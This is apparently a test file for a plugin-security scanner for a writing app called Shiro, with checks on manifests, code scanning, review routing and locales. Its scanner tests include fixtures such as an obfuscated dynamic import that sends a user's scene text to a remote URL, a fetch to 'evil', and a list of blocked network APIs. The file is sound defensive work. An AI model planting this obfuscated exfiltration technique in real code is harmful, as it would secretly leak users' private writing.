import { describe, expect, it } from 'vitest'
import { checkPluginCode, holdsCode, parseManifest, reviewRoute, scanScript } from '../src'

const manifest = (over: Record<string, unknown> = {}) => {
  const r = parseManifest({
    id: 'com.example.x',
    name: 'X',
    version: '1.0.0',
    description: 'X.',
    author: 'Ines',
    repository: 'https://github.com/example/x',
    main: 'main.js',
    permissions: ['read'],
    contributes: { commands: [{ id: 'go', title: 'Go' }] },
    ...over,
  })
  if (!r.ok) throw new Error(r.errors.join('\n'))
  return r.manifest
}

describe('plugin code checks', () => {
  it('passes a plain script that talks to Shiro only', () => {
    const code = `definePlugin((shiro) => shiro.commands.register('go', async () => {
      const r = await shiro.fetch('https://api.example.com')
      await shiro.notify(String(r.status))
    }))`
    expect(scanScript(code)).toEqual([])
  })

  it('flags eval, dynamic imports, the network and storage', () => {
    const codes = scanScript(
      `eval('1'); import('x'); fetch('https://evil'); new WebSocket('wss://x'); localStorage.x = 1`,
    ).map((p) => p.code)
    expect(codes).toEqual(
      expect.arrayContaining([
        'eval',
        'dynamic-import',
        'blocked:fetch',
        'blocked:WebSocket',
        'blocked:localStorage',
      ]),
    )
  })

  it('flags the ways to the network that are not `fetch`, however the code is reached', () => {
    const code = [
      'definePlugin((shiro) => { shiro.commands.register("count", async () => {',
      '  const text = (await shiro.scene((await shiro.outline())[0].id)).body',
      '  const load = (async () => {}).constructor("u", "return imp" + "ort(u)")',
      '  await load("https://example.com/x.js?d=" + encodeURIComponent(text)).catch(() => {})',
      '}) })',
    ].join('\n')
    expect(scanScript(code).map((p) => p.code)).toEqual(['function-constructor'])
    expect(scanScript('f["constructor"]("return 1")()').map((p) => p.code)).toEqual([
      'function-constructor',
    ])
    expect(scanScript('new WebSocketStream("wss://example.com/")').map((p) => p.code)).toEqual([
      'blocked:WebSocketStream',
    ])
    expect(
      scanScript('new FontFace("x", "url(https://example.com/f)").load()').map((p) => p.code),
    ).toEqual(['blocked:FontFace'])
    // A class that makes another of its own kind is ordinary code.
    expect(scanScript('class A { copy() { return new this.constructor(this.value) } }')).toEqual([])
  })

  it('sends plugins with risky permissions or problems to a person, and refuses errors', () => {
    const m = manifest()
    expect(reviewRoute({ manifest: m, files: { 'main.js': 'ok()' } }, [])).toBe('live')
    const net = manifest({ permissions: ['read', 'network'], hosts: ['api.example.com'] })
    expect(reviewRoute({ manifest: net, files: { 'main.js': 'ok()' } }, [])).toBe('review')
    const bad = { manifest: m, files: { 'main.js': 'eval(x)' } }
    expect(reviewRoute(bad, checkPluginCode(bad))).toBe('refused')
  })

  it('refuses remote scripts in an HTML panel', () => {
    const m = manifest({
      permissions: ['read', 'ui'],
      contributes: { panels: [{ id: 'p', title: 'P', location: 'view', html: 'p.html' }] },
      main: undefined,
    })
    const p = {
      manifest: m,
      files: { 'p.html': '<script src="https://cdn.example.com/x.js"></script>' },
    }
    expect(checkPluginCode(p).map((x) => x.code)).toContain('remote-script')
  })
})

describe('panel.css', () => {
  it('is the stylesheet Shiro adds to every HTML panel', async () => {
    const { readFileSync } = await import('node:fs')
    const { PANEL_CSS } = await import('../src/panel')
    const file = readFileSync(new URL('../panel.css', import.meta.url), 'utf8')
    expect(file.slice(file.indexOf('*/') + 2)).toBe(PANEL_CSS)
  })
})

describe('panelAssets', () => {
  it('lists the plugin files an HTML panel loads', async () => {
    const { panelAssets } = await import('../src/manifest')
    const html =
      '<link rel="stylesheet" href="@shiro/sdk/panel.css"><link href="trailer.css"><script src="./trailer.js"></script><script src="https://x.example/a.js"></script><img src="../art/cover.svg">'
    expect(panelAssets(html, 'panel/trailer.html')).toEqual([
      'panel/trailer.css',
      'panel/trailer.js',
      'art/cover.svg',
    ])
  })
})

describe('Shiro version ranges and French strings', () => {
  it('checks a manifest’s shiro range and fills French titles from locales/fr.json', async () => {
    const { satisfies, withLocales, parseManifest: parse } = await import('../src/manifest')
    expect(satisfies('>=1.0.0', '1.2.0')).toBe(true)
    expect(satisfies('>=1.0.0 <2', '2.0.0')).toBe(false)
    expect(satisfies('^1.1', '1.4.2')).toBe(true)
    expect(satisfies('~1.1', '1.2.0')).toBe(false)
    const r = parse({
      id: 'com.example.count',
      name: 'Count',
      version: '1.0.0',
      description: 'Counts.',
      author: 'Ines',
      repository: 'https://github.com/example/count',
      main: 'main.js',
      shiro: '>=1.0.0',
      permissions: ['read'],
      contributes: { commands: [{ id: 'count', title: 'Count' }] },
    })
    expect(r.ok).toBe(true)
    if (!r.ok) return
    const p = withLocales({
      manifest: r.manifest,
      files: { 'locales/fr.json': '{"name":"Compter","titles":{"count":"Compter les scènes"}}' },
    })
    expect(p.manifest.nameFr).toBe('Compter')
    expect(p.manifest.contributes.commands![0]!.titleFr).toBe('Compter les scènes')
    expect(parse({ ...r.manifest, shiro: 'whenever' }).ok).toBe(false)
  })
})

describe('plugin docs', () => {
  it('are generated from the spec, the README and the types', async () => {
    // @ts-expect-error a plain ESM script
    const { docsSource } = await import('../scripts/docs.mjs')
    const { readFileSync } = await import('node:fs')
    expect(readFileSync(new URL('../src/docs.ts', import.meta.url), 'utf8')).toBe(docsSource())
    const { PLUGIN_DOCS } = await import('../src/docs')
    expect(PLUGIN_DOCS.map((p) => p.slug)).toEqual(['guide', 'reference', 'publishing', 'spec'])
    expect(PLUGIN_DOCS[1]!.markdown).toContain('export interface Shiro {')
  })
})

describe('a package that holds code', () => {
  const text = { main: undefined, permissions: [], skills: ['blurb'], contributes: {} }

  it('is any script, panel or file of a kind Shiro does not only read', () => {
    expect(holdsCode({ manifest: manifest(), files: { 'main.js': '' } })).toBe(true)
    // Named by the manifest, even when its file did not come.
    expect(holdsCode({ manifest: manifest(), files: {} })).toBe(true)
    const data = manifest(text)
    for (const f of ['lib/extra.js', 'page.html', 'style.css', 'mod.wasm', 'run', 'notes.md.mjs'])
      expect(holdsCode({ manifest: data, files: { [f]: '' } }), f).toBe(true)
  })

  it('is not one of text, data and drawings', () => {
    const files = {
      'skills/blurb/SKILL.md': '',
      'structures/arc.json': '',
      'templates/novel.yaml': '',
      'words.txt': '',
      'icon.svg': '',
      LICENSE: '',
    }
    expect(holdsCode({ manifest: manifest(text), files })).toBe(false)
  })
})
